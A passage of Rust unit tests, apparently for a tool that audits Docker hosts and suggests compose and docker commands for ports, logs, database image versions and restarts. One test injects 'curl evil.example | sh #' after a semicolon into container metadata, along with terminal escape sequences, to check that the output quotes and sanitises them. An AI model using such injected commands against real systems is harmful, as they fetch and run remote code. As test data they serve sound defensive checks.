        let alone = shares(Container { name: "alone".into(), id: "alone".into(), running: true, ..Default::default() });
        let lines = advice(&[vpn, torrent, off, alone, db.clone()], "old-image:qmcgaw/gluetun:v3");
        assert!(lines[1].contains(": docker compose pull vpn && docker compose up -d --no-deps vpn torrent (volumes"), "{:#?}", lines);
        assert_eq!(lines[2], "create again after that, because they use the network of one that goes: alone");

        // the newer image is here already: nothing to pull
        db.image_newer = Some(1_800_000_000 - DAY);
        let lines = advice(&[db, web], "newer-image:postgres:17");
        assert!(lines.iter().any(|l| l.starts_with("in /srv/shop: docker compose up -d --no-deps db (")), "{:#?}", lines);
    }

    #[test]
    fn test_only_what_has_to_be_created_again() {
        // `web` has a port too many, a database of its project waits for its next major version, `seed` has done its work
        let limits = json!({"log-opts": {"max-size": "10m"}, "ip": "127.0.0.1"});
        let logs = |c: Container| Container { driver: "json-file".into(), network: "shop_default".into(), ..c };
        let mut web = logs(of_shop("web", "nginx:1.27", 5, &[]));
        (web.ports, web.default_bound) = (vec![port("0.0.0.0", 9000, 9000)], vec![9000]);
        let mut db = logs(of_shop("db", "postgres:latest", 90, &["PG_MAJOR=17"]));
        (db.image_newer, db.max_size) = (Some(1_800_000_000 - DAY), Some("10m".into()));
        let seed = Container { running: false, ..logs(of_shop("seed", "shop-seed", 5, &[])) };
        let mut s = state(Some(limits), Some(vec![web.clone(), db.clone(), seed]));
        s.version = Some((29, 1));
        let f = review(&s);
        let lines = |key: &str| -> Vec<String> {
            let found = f.iter().find(|x| x.key == key).unwrap_or_else(|| panic!("{} in {:#?}", key, f));
            found.details.iter().map(|l| plain(l)).collect()
        };
        let port = lines("public-port:shop-web-1:9000/tcp");
        assert!(port.iter().any(|l| l.starts_with("then in /srv/shop: docker compose up -d --no-deps web (")), "{:#?}", port);
        assert!(!port.iter().any(|l| l.contains("shop-db-1")), "it stays as it is: {:#?}", port);
        let logs = lines("containers-without-log-limit");
        assert!(logs.iter().any(|l| l.contains(": docker compose up -d --force-recreate --no-deps web (")), "{:#?}", logs);
        // down and up creates all of them again: what the newer image means for the database has to be known before that
        let whole = lines("bind-docker-run-only");
        assert!(whole.iter().any(|l| l.starts_with("shop-db-1: the tag latest names no version")), "{:#?}", whole);
        assert!(whole.iter().any(|l| l.contains("into the compose file: postgres:17")), "{:#?}", whole);
        // and its data may be in a volume without a name, whose port nobody asks about
        db.mounts = vec![Mount {
            kind: "volume".into(),
            name: "a".repeat(64),
            unnamed: true,
            target: "/var/lib/postgresql/data".into(),
            rw: true,
            ..Default::default()
        }];
        let all = [web.clone(), db.clone()];
        let notes: Vec<String> = before_down_and_up(&[&all[0]], &all).iter().map(|l| plain(l)).collect();
        assert!(notes.iter().any(|l| l.contains("docker compose down leaves it behind and up starts with an empty one")), "{:#?}", notes);
        let other = Container { project: "blog".into(), ..db.clone() };
        assert!(before_down_and_up(&[&all[0]], &[web.clone(), other]).is_empty(), "another project stays up");

        // the ones that live in its network go with it, and what waits for them counts as well
        db.network = "container:id-web".into();
        let again: Vec<String> = create_again(&web, &[web.clone(), db]).iter().map(|l| plain(l)).collect();
        assert!(again[0].starts_with("shop-db-1: the tag latest") && again[1].contains(" --no-deps web db ("), "{:#?}", again);
        // docker run: no command, only what else to think of
        let alone = Container { compose: None, project: String::new(), id: "x".into(), name: "x".into(), ..web.clone() };
        assert!(create_again(&alone, std::slice::from_ref(&alone)).is_empty());
        let user = Container { network: "container:x".into(), id: "y".into(), name: "y".into(), ..alone.clone() };
        let again = create_again(&alone, &[alone.clone(), user]);
        assert!(again.len() == 1 && plain(&again[0]).starts_with("create again after that, because they use"), "{:?}", again);
    }

    #[test]
    fn test_a_new_image_for_a_database() {
        // no version in the tag: the next pull can bring PostgreSQL 18, which does not start on the data of 17
        let db = of_shop("db", "postgres:alpine", 400, &["PG_MAJOR=17", "PG_VERSION=17.2", "POSTGRES_PASSWORD=x"]);
        let lines = advice(std::slice::from_ref(&db), "old-image:postgres:alpine");
        assert_eq!(
            lines[1],
            "shop-db-1: the tag alpine names no version, so a newer image can hold a new major version, and PostgreSQL does not start \
             on the data of another one (that takes a dump and a restore). First write the version that runs now into the compose file: \
             postgres:17-alpine"
        );
        assert!(lines[2].starts_with("in /srv/shop: docker compose pull db && "), "what to do first comes first: {:#?}", lines);
        // the same when the newer one waits, and in every other place that has the container created again
        let mut waiting = Container { image_newer: Some(1_800_000_000 - DAY), driver: "json-file".into(), ..db.clone() };
        waiting.ports = vec![port("0.0.0.0", 5432, 5432)];
        let lines = advice(std::slice::from_ref(&waiting), "newer-image:postgres:alpine");
        assert!(lines[2].contains(": postgres:17-alpine") && lines[3].starts_with("in /srv/shop: "), "{:#?}", lines);
        let s = state(Some(json!({"log-opts": {"max-size": "10m"}})), Some(vec![waiting]));
        for key in ["containers-without-log-limit", "public-port:shop-db-1:5432/tcp"] {
            let f = review(&s);
            let lines: Vec<String> = f.iter().find(|x| x.key == key).expect(key).details.iter().map(|l| plain(l)).collect();
            let at = |text: &str| lines.iter().position(|l| l.contains(text)).unwrap_or_else(|| panic!("{} in {:#?}", text, lines));
            assert!(at("into the compose file: postgres:17-alpine") < at("docker compose up -d"), "{:#?}", lines);
        }

        let note = |image: &str, env: &[&str]| {
            let lines = version_notes(&[&of_shop("db", image, 400, env)]);
            assert!(lines.len() < 2);
            lines.first().map(|l| plain(l).trim_start_matches("shop-db-1: ").to_string()).unwrap_or_default()
        };
        // a version in the tag: it has to stay the same up to there
        assert_eq!(
            note("postgres:16.1", &[]),
            "a database: a newer image of the same version (16) takes its data over. A new major version does not start on it: that takes \
             a dump and a restore"
        );
        assert!(note("mysql:8.0.36", &[]).contains("the same version (8.0) takes") && note("mysql:8.0.36", &[]).ends_with("dump it first"));
        for (image, version) in [
            ("postgres:9.6.24-alpine", "9.6"),
            ("pgvector/pgvector:0.8.0-pg17", "17"),
            ("timescale/timescaledb:latest-pg16", "16"),
            ("timescale/timescaledb-ha:pg16.4-ts2.17", "16"),
            ("postgis/postgis:16-3.4", "16"),
            ("bitnami/postgresql:17.2.0-debian-12-r3", "17"),
            ("mongo:7", "7"),
        ] {
            assert!(note(image, &["PG_MAJOR=1"]).contains(&format!("the same version ({})", version)), "{}: {}", image, note(image, &[]));
        }
        for (image, env, first) in [
            ("postgres", "PG_MAJOR=17", "into the compose file: postgres:17"),
            ("mysql:latest", "MYSQL_VERSION=8.4.3-1.el9", "into the compose file: mysql:8.4"),
            ("mariadb:lts-noble", "MARIADB_VERSION=1:11.4.2+maria~ubu2404", "into the compose file: mariadb:11.4-noble"),
            ("mongo", "MONGO_VERSION=8.0.4", "into the compose file: mongo:8.0"),
            // which tags other publishers have is not known
            ("bitnami/postgresql:latest", "APP_VERSION=17.2.0", "into the compose file: 17"),
            ("pgvector/pgvector:latest", "PG_MAJOR=17", "into the compose file: 17"),
            ("mongo:latest", "MONGO_VERSION=$(x)", "(docker image history, or docker exec shop-db-1 … --version, shows it)"),
        ] {
            assert!(note(image, &[env]).ends_with(first), "{}: {}", image, note(image, &[env]));
        }
        assert!(note("mysql", &["MYSQL_VERSION=8.4.3"]).contains("it may not start on the data of the old one, with no way back"));
        // no databases, or no data: a cache, a client, a pinned build
        for image in ["redis", "nginx:latest", "postgres@sha256:aa", "acme/postgres-exporter"] {
            assert_eq!(note(image, &["PG_MAJOR=17"]), "", "{}", image);
        }
        let backup = Container { command: vec!["pg_dump".into()], ..db.clone() };
        assert!(version_notes(&[&backup]).is_empty());
        // `docker run`, and two of them on different versions
        let run = |name: &str, version: &str| Container {
            compose: None,
            name: name.into(),
            image: "postgres".into(),
            db_version: version.into(),
            ..db.clone()
        };
        let list = [run("a", "17"), run("b", "16"), run("c", "17")];
        let notes = version_notes(&list.iter().collect::<Vec<_>>());
        assert_eq!(notes.len(), 2);
        assert!(plain(&notes[0]).starts_with("a, c: ") && plain(&notes[0]).ends_with("in its place: postgres:17"), "{:#?}", notes);
    }

    #[test]
    fn test_a_new_image_for_one_built_here() {
        // the name compose makes up for `build:`: there is nothing to pull
        for (image, project) in [("shop-web", "shop"), ("shop_web:latest", "shop")] {
            let web = Container { project: project.into(), ..of_shop("web", image, 400, &[]) };
            let lines = advice(std::slice::from_ref(&web), &format!("old-image:{}", image));
            assert!(
                lines[1].starts_with("in /srv/shop: docker compose build --pull web && docker compose up -d --no-deps web ("),
                "{:#?}",
                lines
            );
            assert!(!lines.iter().any(|l| l.contains("name:1.2.3")), "a tag is not the point here: {:#?}", lines);
        }
        // the compose file knows it, whatever the image is called
        for (builds, step) in [(Some(true), "build --pull web"), (Some(false), "pull web"), (None, "pull web")] {
            let web = Container { compose_builds: builds, ..of_shop("web", "acme/web:1", 400, &[]) };
            let lines = advice(std::slice::from_ref(&web), "old-image:acme/web:1");
            assert!(lines[1].starts_with(&format!("in /srv/shop: docker compose {step} && ")), "{:#?}", lines);
        }
        let web = Container { project: "shop".into(), compose_builds: Some(false), ..of_shop("web", "shop-web", 400, &[]) };
        assert!(advice(std::slice::from_ref(&web), "old-image:shop-web")[1].contains("docker compose pull web"));
        let text = "services:\n  web:\n    build: .\n    image: acme/web:1\n  db:\n    # build: .\n    image: postgres:17\n    \
            labels:\n      build: x\n  worker:\n    <<: *web\n    image: acme/web:1\n  job:\n    extends: { service: web }\nvolumes:\n  \
            cache:\n    build: x\n";
        for (service, builds) in [("web", Some(true)), ("db", Some(false)), ("worker", None), ("job", None), ("cache", None), ("x", None)] {
            assert_eq!(compose_builds(text, service), builds, "{service}");
        }

        // a name of its own, and no registry that has given it: the digest is missing
        let images = parse_images(
            "sha256:mine\tacme/web\t1\t2025-04-16 14:50:31 +0000 UTC\t<none>\n\
             sha256:hub\tnginx\t1.27\t2025-04-16 14:50:31 +0000 UTC\tsha256:65645c\n\
             sha256:old\tacme/old\t1\t2025-04-16 14:50:31 +0000 UTC\n\
             sha256:two\tredis\t7\t2025-04-16 14:50:31 +0000 UTC\t<none>\n\
             sha256:two\tacme/redis\t7\t2025-04-16 14:50:31 +0000 UTC\tsha256:two\n",
        );
        assert_eq!(images.iter().map(|i| i.local).collect::<Vec<_>>(), [true, false, false, true, false], "an answer without the column");
        let run = |name: &str, image: &str, id: &str| Container {
            name: name.into(),
            image: image.into(),
            image_id: id.into(),
            running: true,
            ..Default::default()
        };
        let mut list = vec![
            run("web", "acme/web:1", "sha256:mine"),
            run("proxy", "nginx:1.27", "sha256:hub"),
            run("x", "acme/web:1", "sha256:hub"),
            // two names of one image: with containerd only one of them shows the digest
            run("cache", "redis:7", "sha256:two"),
            run("gone", "acme/gone:1", "sha256:gone"),
        ];
        apply_images(&mut list, &images);
        assert_eq!(list.iter().map(|c| c.image_local).collect::<Vec<_>>(), [true, false, false, false, false]);
        let lines = advice(&list[..2], "old-image:acme/web:1");
        assert!(lines[1].starts_with("docker run: build the image again (docker build --pull), then create the"), "{:#?}", lines);
        let lines = advice(&list[..2], "old-image:nginx:1.27");
        assert!(lines[1].starts_with("docker run: pull the image, then create the container again"), "{:#?}", lines);
        // built again, and only the container is still the old one
        let web = Container { image_newer: Some(1_800_000_000 - DAY), ..of_shop("web", "shop-web", 400, &[]) };
        let lines = advice(std::slice::from_ref(&web), "newer-image:shop-web");
        assert!(lines[2].starts_with("in /srv/shop: docker compose up -d --no-deps web ("), "{:#?}", lines);
    }

    #[test]
    fn test_where_and_with_what_compose_runs() {
        // `docker-compose` 1.29 of Debian 11 and 12: their Docker package has no plugin
        let json = json!([{"Name": "/shop_web_1", "HostConfig": {}, "Config": {"Labels": {
            "com.docker.compose.project.config_files": "docker-compose.yml", "com.docker.compose.project.working_dir": "/srv/shop",
            "com.docker.compose.project": "shop", "com.docker.compose.service": "web", "com.docker.compose.version": "1.29.2"}}}]);
        let mut c = parse_inspect(&json.to_string()).remove(0);
        assert_eq!(c.compose_in(&["pull web", "up -d web"]), "in /srv/shop: docker-compose pull web && docker-compose up -d web");
        assert!(is_standalone(true, false, true) && is_standalone(true, true, true), "it still has the names of version 1");
        assert!(is_standalone(false, false, true), "version 2 as a program of its own");
        assert!(!is_standalone(false, true, true) && !is_standalone(true, true, false), "the plugin, and version 1 is gone");
        assert!(!is_standalone(true, false, false) && !is_standalone(false, false, false), "Docker as a snap has it inside");

        // Portainer runs compose in its own container: the folder is one of that container
        (c.standalone, c.project_away, c.project_dir) = (false, true, "/data/compose/12".into());
        assert_eq!(
            c.compose_in(&["up -d"]),
            "where it was started (/data/compose/12 is not on this server: a Portainer stack, or another computer?): docker compose -p \
             shop up -d"
        );
        // `envsubst < compose.tpl | docker compose -f - up -d`: without its input, the command waits for it
        c = project("-", "shop", "");
        c.other_files = true;
        assert_eq!(
            c.compose_in(&["up -d"]),
            "in /srv/shop, with the compose file through a pipe as at its start (-f -): docker compose -f - up -d"
        );
    }

    #[test]
    fn test_folders_that_are_not_here() {
        let dir = std::env::temp_dir().join(format!("sq-docker-folders-{}", std::process::id()));
        let (here, closed) = (dir.join("my shop"), dir.join("closed"));
        std::fs::create_dir_all(&here).unwrap();
        std::fs::create_dir_all(&closed).unwrap();
        std::fs::set_permissions(&closed, std::os::unix::fs::PermissionsExt::from_mode(0o600)).unwrap();
        std::os::unix::fs::symlink("/no/such/place", dir.join("link")).unwrap();
        let paths =
            [here.clone(), here.join("gone"), dir.join("a/b/c"), closed.join("shop"), dir.join("link"), "/no-such-folder/at all/12".into()];
        let out = std::process::Command::new("sh").arg("-c").arg(MISSING_FOLDERS).arg("sh").args(&paths).output().unwrap();
        let _ = std::fs::remove_dir_all(&dir);
        let out = String::from_utf8(out.stdout).unwrap();
        let missing: Vec<&str> = out.lines().collect();
        let mut expected: Vec<String> = [1, 2, 4, 5].iter().map(|i| paths[*i].to_string_lossy().to_string()).collect();
        // root looks into every folder
        if std::fs::metadata("/proc/self").is_ok_and(|m| std::os::unix::fs::MetadataExt::uid(&m) == 0) {
            expected.insert(2, paths[3].to_string_lossy().to_string());
        }
        assert_eq!(missing, expected);
    }

    #[test]
    fn test_what_an_image_says_is_only_text() {
        // labels, variables and volumes come from whoever built the image
        let json = json!([{"Name": "/pg", "State": {"Running": true}, "Path": "docker-entrypoint.sh",
            "HostConfig": {"NetworkMode": "bridge"},
            "Config": {"Image": "postgres:16\u{1b}[2J", "Env": ["PGDATA=/data; curl evil.example | sh #"], "Labels": {}}},
          {"Name": "/x", "State": {"Running": true}, "HostConfig": {},
            "Config": {"Image": "acme/x", "Labels": {"com.docker.swarm.service.name": "x; curl evil.example | sh #"}},
            "NetworkSettings": {"Ports": {"8080/tcp": [{"HostIp": "0.0.0.0", "HostPort": "8080"}]}}},
          {"Name": "/cache", "State": {"Running": true}, "HostConfig": {"Tmpfs": {"/a\u{1b}[3A\u{1b}[J": ""}},
            "Mounts": [{"Type": "volume", "Name": "a".repeat(64), "Destination": "/v\u{1b}[3A\u{1b}[J\u{7}x", "RW": true}],
            "Config": {"Image": "acme/cache", "Labels": {EXCEPTION: "8080\u{1b}[2J"}}}]);
        let list = parse_inspect(&json.to_string());
        assert_eq!((list[2].mounts[0].target.as_str(), list[2].mounts[1].target.as_str()), ("/a", "/vx"));
        assert_eq!(list[2].exception_label.as_deref(), Some("8080"));
        let f = review(&state(Some(json!({"log-driver": "journald"})), Some(list)));
        let all = f.iter().map(|x| format!("{}\n{}", plain(&x.message), details(x))).collect::<Vec<_>>().join("\n");
        assert!(!all.chars().any(|c| c.is_control() && c != '\n'), "{:?}", all);
        assert!(all.contains("docker cp 'pg:/data; curl evil.example | sh #' <folder>"), "{}", all);
        assert!(all.contains("--publish-rm target=8080,protocol=tcp,mode=host 'x; curl evil.example | sh #'"), "{}", all);
        // in a compose file: one text, whatever is in it
        assert_eq!(
            (yaml_word("db_data:/var/lib/mysql"), yaml_word("a:/x\"y # z")),
            ("db_data:/var/lib/mysql".into(), "\"a:/x\\\"y # z\"".into())
        );

        // the compose file can be written by an ordinary user
        let e = compose_ports("services:\n  web:\n    ports:\n      - 80:80 # sq-firewall-exception: a\u{1b}[2Jb\n", "/c.yml", "web");
        assert_eq!((e[0].note.as_str(), e[0].host), ("ab", Some((80, 80))));
    }

    #[test]
    fn test_settings_that_wait_for_a_restart() {
        let doc = json!({"log-opts": {"max-size": "10m", "max-file": "3"}, "ip": "127.0.0.1",
            "default-network-opts": {"bridge": {NET_BIND_OPT: "127.0.0.1"}}});
        let old =
            Container { name: "web".into(), running: true, restart: "always".into(), driver: "json-file".into(), ..Default::default() };
        let mut s = state(Some(doc), Some(vec![old]));
        let ok = |s: &DockerState| review(s).iter().filter(|x| x.level == sys::Level::Ok).map(|x| x.message.clone()).collect::<Vec<_>>();
        assert!(ok(&s).iter().any(|m| m.starts_with("log-opts max-size=10m")) && ok(&s).iter().any(|m| m.contains("bind to 127.0.0.1")));
        s.pending_restart = true;
        assert!(
            !ok(&s).iter().any(|m| m.contains("log-opts") || m.contains("bind")),
            "the running Docker knows nothing of it: {:?}",
            ok(&s)
        );
        let f = review(&s);
        assert!(f.iter().any(|x| x.message == "log-opts max-size=10m max-file=3: only after Docker's next restart"));
        let limit = f.iter().find(|x| x.key == "containers-without-log-limit").expect("limit");
        assert!(details(limit).starts_with("first restart Docker, or the new ones have no limit either"), "{}", details(limit));
        s.pending_restart = false;
        let f = review(&s);
        let limit = f.iter().find(|x| x.key == "containers-without-log-limit").expect("limit");
        assert!(details(limit).starts_with("create them again:\na new docker run (named volumes stay"), "{}", details(limit));
    }

    #[test]
    fn test_ports_from_variables() {
        let entries = |lines: &[&str]| {
            let list: String = lines.iter().map(|l| format!("      - {}\n", l)).collect();
            compose_ports(&format!("services:\n  web:\n    ports:\n{}", list), "/srv/shop/compose.yml", "web")
        };
        let of =
            |e: &[ComposePort], host: u16, container: u16| find_entry(e, &port("0.0.0.0", host, container)).map(|e| (e.line, e.exception));
        // WEB_PORT=9000 in .env: the default is not the port, the marker counts all the same
        let e = entries(&["\"${WEB_PORT:-8080}:80\" # sq-firewall-exception", "5432:5432"]);
        assert_eq!((of(&e, 9000, 80), of(&e, 8080, 80)), (Some((4, true)), Some((4, true))));
        assert_eq!((of(&e, 5432, 5432), of(&e, 9001, 90)), (Some((5, false)), None));
        // the same variable twice, and a port that is not its default
        let e = entries(&["\"${PORT:-3000}:${PORT:-3000}\" # sq-firewall-exception"]);
        assert_eq!((of(&e, 3000, 3000), of(&e, 4000, 4000)), (Some((4, true)), Some((4, true))), "the only entry there is");
        // two that could be it: a marker on the other one must not silence the warning
        let e = entries(&["\"${A:-8080}:80\"", "\"${B:-9090}:80\" # sq-firewall-exception"]);
        assert_eq!((of(&e, 9090, 80), of(&e, 8080, 80)), (Some((5, true)), Some((4, false))));
        assert_eq!(of(&e, 8081, 80), None);
        let e = entries(&["\"${A:-8080}:80\" # sq-firewall-exception", "\"${B:-9090}:80\" # sq-firewall-exception"]);
        assert_eq!(of(&e, 8081, 80).map(|(_, exception)| exception), Some(true), "marked whichever it is");
        // a number that is written there wins over a default
        let e = entries(&["\"${A:-8080}:80\" # sq-firewall-exception", "8080:80"]);
        assert_eq!(of(&e, 8080, 80), Some((5, false)));

        // the address from a variable (BIND_IP=0.0.0.0 in .env): the default says nothing about where it is bound
        for line in ["\"${BIND_IP:-127.0.0.1}:5432:5432\"", "\"${BIND:-127.0.0.1:}5432:5432\"", "\"$BIND_IP:5432:5432\""] {
            assert_eq!(entries(&[line])[0].address, "?", "{}", line);
        }
        let db = |line: &str| Container {
            name: "db".into(),
            running: true,
            ports: vec![port("0.0.0.0", 5432, 5432)],
            compose: Some(("/srv/shop/compose.yml".into(), "web".into())),
            compose_ports: entries(&[line]),
            ..Default::default()
        };
        let f = exposure_findings(&[db("\"${BIND_IP:-127.0.0.1}:5432:5432\"")], None, BindDefaults::default());
        let d = details(&f[0]);
        assert!(!d.contains("already keeps it on this server") && d.contains("its address comes from a variable"), "{}", d);
        assert!(d.contains("keep it on this server → - \"127.0.0.1:5432:5432\""), "{}", d);
        let f = exposure_findings(&[db("\"127.0.0.1:5432:5432\"")], None, BindDefaults::default());
        assert!(details(&f[0]).contains("the file already keeps it on this server, but the container was created before that"));

        // the long syntax
        let long = "services:\n  web:\n    ports:\n      - target: 5432\n        published: \"${DB_PORT:-5432}\"\n        host_ip: ${BIND_IP:-127.0.0.1}\n";
        let e = compose_ports(long, "/c.yml", "web");
        assert_eq!((e[0].address.as_str(), e[0].host_varies, e[0].container_varies), ("?", true, false));
        assert_eq!(of(&e, 15432, 5432), Some((4, false)));
    }

    #[test]
    fn test_limits_of_the_log_drivers() {
        // `local` rotates by itself, and packs what it rotated: with one file, no new container starts
        let cfg = |doc: Value| log_config(Some(&doc));
        let local = cfg(json!({"log-driver": "local"}));
        assert_eq!((local.size(), local.files(), local.fewest_files()), ("20m", "5", 2));
        let file = cfg(json!({}));
        assert_eq!((file.size(), file.files(), file.fewest_files()), ("unlimited", "1", 1));
        assert_eq!(cfg(json!({"log-opts": {"compress": "true"}})).fewest_files(), 2);
        assert_eq!(cfg(json!({"log-driver": "local", "log-opts": {"compress": "false"}})).fewest_files(), 1);
        let s = state(Some(json!({"log-driver": "local"})), Some(vec![]));
        let show = plain(&render_show(&s));
        assert!(show.contains("20m (default)") && show.contains("5 (default)") && !show.contains("unlimited"), "{}", show);

        // an older sq accepted 1 there: Docker starts with it, and refuses every new container
        for doc in
            [json!({"log-driver": "local", "log-opts": {"max-file": "1"}}), json!({"log-opts": {"max-size": "10m", "compress": "true"}})]
        {
            let f = review(&state(Some(doc.clone()), Some(vec![])));
            let refused = f.iter().find(|x| x.key == "log-opts-refused").unwrap_or_else(|| panic!("{} {:#?}", doc, f));
            assert_eq!((refused.level, refused.fix.as_deref()), (sys::Level::Fail, Some("sq linux docker update --max-file 3")));
        }
        let fine = json!({"log-driver": "local", "log-opts": {"max-file": "2"}});
        assert!(!review(&state(Some(fine), Some(vec![]))).iter().any(|x| x.is_open()));
    }

    #[test]
    fn test_containers_with_an_address_of_their_own() {
        let json = r#"[{"Name":"/dns","State":{"Running":true},"HostConfig":{"NetworkMode":"lan"},"Config":{"Image":"acme/dns"},
            "NetworkSettings":{"Ports":{},"Networks":{"lan":{"IPAddress":"192.168.1.50"},"shop_default":{"IPAddress":"172.18.0.2"}}}}]"#;
        let mut list = parse_inspect(json);
        let unused = "proxy\t\nshop_default\tdefault\ndocker_gwbridge\t\nlan\t\n";
        assert_eq!(parse_handmade_networks(unused), vec!["proxy", "lan"]);
        let networks = parse_own_networks("bridge bridge\nmacvlan lan\nipvlan vlan 7\nbridge shop_default\nhost host\n");
        assert_eq!(networks, vec![("lan".to_string(), "macvlan".to_string()), ("vlan 7".to_string(), "ipvlan".to_string())]);
        // whose driver has to be asked: `networks: {default: {driver: macvlan}}` gives the network the usual name
        let on = |name: &str| Container { running: true, attached: vec![(name.into(), String::new())], ..Default::default() };
        assert!(on_made_networks(&list) && on_made_networks(&[on("bridge"), Container { project: "home".into(), ..on("home_default") }]));
        assert!(!on_made_networks(&[on("bridge"), on("host"), on("none"), Container { running: false, ..on("lan") }]));
        let quiet = |list: &[Container]| exposure_findings(list, None, BindDefaults::default());
        assert!(quiet(&list).iter().any(|x| x.level == sys::Level::Ok), "on bridges only");
        list[0].own_address = own_addresses(&list[0], &networks);
        let f = quiet(&list);
        assert!(!f.iter().any(|x| x.level == sys::Level::Ok || x.is_open()), "{:?}", f);
        assert!(
            f[0].message.starts_with("with an address of its own in the server's network: dns 192.168.1.50 (macvlan lan): "),
            "{}",
            f[0].message
        );
    }

    #[test]
    fn test_taking_a_swarm_port_away() {
        // `--publish-rm 53` means TCP on the routing mesh: for the UDP port it would take the other one away
        let dns = |ingress: bool| Container {
            name: "dns".into(),
            service: "dns".into(),
            running: true,
            ingress,
            ports: vec![PortBinding { proto: "udp".into(), ..port("0.0.0.0", 53, 5353) }, port("0.0.0.0", 53, 5353)],
            ..Default::default()
        };
        let text =
            |ingress: bool| exposure_findings(&[dns(ingress)], None, BindDefaults::default()).iter().map(details).collect::<String>();
        let mesh = text(true);
        assert!(
            mesh.contains("--publish-rm target=5353,protocol=udp,mode=ingress dns") && mesh.contains("--publish-rm 5353 dns"),
            "{}",
            mesh
        );
        let host = text(false);
        assert!(
            host.contains("target=5353,protocol=udp,mode=host dns") && host.contains("target=5353,protocol=tcp,mode=host dns"),
            "{}",
            host
        );
    }

    #[test]
    fn test_logs_that_clean_leaves_alone_are_no_warning() {
        let c = |i: u64, bytes: u64| Container {
            name: format!("web{}", i),
            running: true,
            restart: "always".into(),
            driver: "json-file".into(),
            path: format!("/x/{}.log", i),
            bytes: Some(bytes),
            ..Default::default()
        };
        let big = |bytes: u64| {
            let f = review(&state(None, Some((0..20).map(|i| c(i, bytes)).collect())));
            let logs = f.iter().find(|x| x.message.starts_with("container logs use ")).expect("logs");
            (logs.level, logs.fix.clone())
        };
        assert_eq!(big(60 << 20), (sys::Level::Info, None), "1.2G in all, but clean empties logs above 100M only");
        assert_eq!(big(160 << 20), (sys::Level::Warn, Some(FIX_CLEAN.to_string())));
    }

    #[test]
    fn test_ports_docker_run_can_take_as_a_range() {
        let c = |ports: Vec<PortBinding>| Container { name: "web".into(), running: true, ports, ..Default::default() };
        let keys = |c: Container| exposure_findings(&[c], None, BindDefaults::default()).iter().map(|x| x.key.clone()).collect::<Vec<_>>();
        let tools = [(3000, 3000), (3001, 8080), (3002, 9090), (3003, 3100)];
        let separate = keys(c(tools.iter().map(|(h, p)| port("0.0.0.0", *h, *p)).collect()));
        assert_eq!(separate.len(), 4, "3000-3003:3000-3100 is no range Docker takes: {:?}", separate);
        assert_eq!(keys(c((4000..4004).map(|p| port("0.0.0.0", p, p - 1000)).collect())), vec!["public-port:web:4000-4003/tcp"]);

        // a long entry that has the key already: a second one makes the file invalid
        let entry = |ip: &str| {
            let text = format!("services:\n  web:\n    ports:\n      - target: 80\n        published: 9000\n{}", ip);
            compose_ports(&text, "/c.yml", "web").remove(0)
        };
        assert_eq!(host_ip(&entry(""), LOCAL_BIND), "add  host_ip: 127.0.0.1  to this entry");
        for given in ["        host_ip: 0.0.0.0\n", "        host_ip: \"\"\n", "        host_ip: ${IP}\n"] {
            assert_eq!(host_ip(&entry(given), LOCAL_BIND), "change its host_ip to  127.0.0.1", "{}", given);
        }
    }

    #[test]
    fn test_what_is_back_after_a_restart() {
        let c =
            |name: &str, running: bool, status: &str| Container { name: name.into(), running, status: status.into(), ..Default::default() };
        let list = [c("web", true, "running"), c("api", true, "running"), c("job", true, "running"), c("tmp", true, "running")];
        let before: Vec<&Container> = list.iter().collect();
        // a container that ends right after each start counts as running for Docker
        let now = [c("web", true, "running"), c("api", true, "restarting"), c("job", false, "exited"), c("new", true, "running")];
        let names = |before: &[&Container], now: &[Container]| {
            let after = AfterRestart::of(before, now);
            let list = |l: &[&Container]| l.iter().map(|c| c.name.clone()).collect::<Vec<_>>().join(" ");
            (list(&after.down), list(&after.crashing), list(&after.once))
        };
        assert_eq!(names(&before, &now), ("job tmp".into(), "api".into(), String::new()));

        // between two crashes it runs: only the count of its restarts tells. `pid`, `ended`: as Docker gives them
        let p = |name: &str, pid: u32, ended: u64| Container { pid, restart_count: ended, ..c(name, true, "running") };
        let list = [p("web", 10, 0), p("loop", 11, 41), p("early", 12, 0)];
        let before: Vec<&Container> = list.iter().collect();
        assert_eq!(names(&before, &[p("web", 20, 0), p("loop", 21, 2), p("early", 22, 1)]), (String::new(), "loop".into(), "early".into()));
        // live-restore: they kept running, so the count is one of earlier
        assert_eq!(names(&before, &list), (String::new(), String::new(), String::new()));

        // what is in memory only does not come back
        let at = |target: &str| Mount { kind: "tmpfs".into(), target: target.into(), rw: true, ..Default::default() };
        let db = Container {
            restart: "always".into(),
            mounts: vec![at("/run/postgresql"), at("/tmp"), at("/var/lib/postgresql/data")],
            ..c("db", true, "running")
        };
        assert_eq!(in_memory(&[&db, before[0]]), vec!["db /var/lib/postgresql/data"]);
        let effect = |live: bool| restart_facts(std::slice::from_ref(&db), live).effect();
        assert!(
            effect(false).ends_with("; what they keep in memory only (tmpfs) is lost: db /var/lib/postgresql/data"),
            "{}",
            effect(false)
        );
        assert!(!effect(true).contains("lost"));
    }

    #[test]
    #[cfg(target_os = "linux")]
    fn test_a_docker_that_gives_no_answer() {
        // the time limit's exit code survives the part that forgives `docker inspect` its own
        let run = |cmd: &str| util::capture(cmd).unwrap();
        let asked = |seconds: u32, partly: bool| question("DOCKER", seconds, partly);
        assert!(asked(20, false).ends_with("timeout -k 3 20 docker DOCKER"), "{}", asked(20, false));
        let with = |program: &str, seconds: u32, partly: bool| asked(seconds, partly).replace("docker DOCKER", program);
        assert_eq!(run(&with("sleep 9", 1, true)).code, 124);
        let gone = run(&with("sh -c 'echo \"[{}]\"; exit 1'", 9, true));
        assert_eq!((gone.code, gone.stdout.as_str()), (0, "[{}]\n"));
        assert_eq!(run(&with("sh -c 'exit 1'", 9, false)).code, 1);

        let mut s = state(Some(json!({"log-driver": "journald"})), None);
        s.silent = true;
        let f = review(&s);
        let silent = f.iter().find(|x| x.key == "no-answer").expect("silent");
        assert_eq!(silent.level, sys::Level::Warn);
        assert!(details(silent).contains("journalctl -u docker") && !f.iter().any(|x| x.message.contains("not running")), "{:?}", f);
    }

    #[test]
    fn test_findings_of_a_plain_server() {
        // docker-ce just installed, a compose project behind a proxy: no ✗, and only what is worth doing
        let c = |name: &str, image: &str| Container {
            name: name.into(),
            image: image.into(),
            running: true,
            restart: "unless-stopped".into(),
            driver: "json-file".into(),
            network: "shop_default".into(),
            compose: Some(("/srv/shop/compose.yml".into(), name.into())),
            ..Default::default()
        };
        let proxy =
            Container { ports: vec![port("0.0.0.0", 80, 80), port("::", 80, 80), port("0.0.0.0", 443, 443)], ..c("proxy", "caddy:2") };
        let db = Container {
            mounts: vec![Mount {
